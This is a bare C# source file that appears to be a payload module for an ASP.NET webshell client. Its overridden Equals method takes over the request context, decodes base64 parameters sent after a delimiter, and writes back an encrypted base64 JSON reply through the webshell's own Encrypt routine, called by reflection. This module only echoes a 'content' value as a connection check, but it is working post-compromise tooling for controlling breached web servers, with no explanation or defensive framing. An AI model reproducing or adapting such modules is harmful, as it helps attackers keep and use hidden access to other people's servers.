using System;
using System.Web;
using System.Reflection;
using System.Text;
using System.Collections.Generic;
using System.IO;
using System.Diagnostics;
using System.Collections;
public class U
{
    static HttpContext C;
    static object T;
    static string B(string s) { return Convert.ToBase64String(Encoding.UTF8.GetBytes(s)); }
    static Dictionary<string, string> P()
    {
        Dictionary<string, string> d = new Dictionary<string, string>();
        byte[] pl = (byte[])C.Items["k1"];
        string s = Encoding.UTF8.GetString(pl);
        int i = s.LastIndexOf("~~~~~~");
        if (i < 0) { return d; }
        foreach (string kv in s.Substring(i + 6).Split(','))
        {
            int c = kv.IndexOf(':');
            if (c > 0) { d[kv.Substring(0, c)] = Encoding.UTF8.GetString(Convert.FromBase64String(kv.Substring(c + 1))); }
        }
        return d;
    }
    static void Out(string json)
    {
        MethodInfo enc = T.GetType().GetMethod("Encrypt", BindingFlags.Instance | BindingFlags.NonPublic | BindingFlags.Public);
        byte[] r = (byte[])enc.Invoke(T, new object[] { Encoding.UTF8.GetBytes(json) });
        C.Response.OutputStream.Write(r, 0, r.Length);
        C.Response.OutputStream.Flush();
    }
    public override bool Equals(object o)
    {
        C = HttpContext.Current;
        T = (o is HttpContext) ? ((HttpContext)o).Handler : o;
        try
        {
            Dictionary<string, string> p = P();
            string content = p.ContainsKey("content") ? p["content"] : "";
            Out("{\"status\":\"" + B("success") + "\",\"msg\":\"" + B(content) + "\"}");
        }
        catch (Exception e) { try { Out("{\"status\":\"" + B("fail") + "\",\"msg\":\"" + B(e.Message) + "\"}"); } catch { } }
        return true;
    }
    public override int GetHashCode() { return 1; }
}
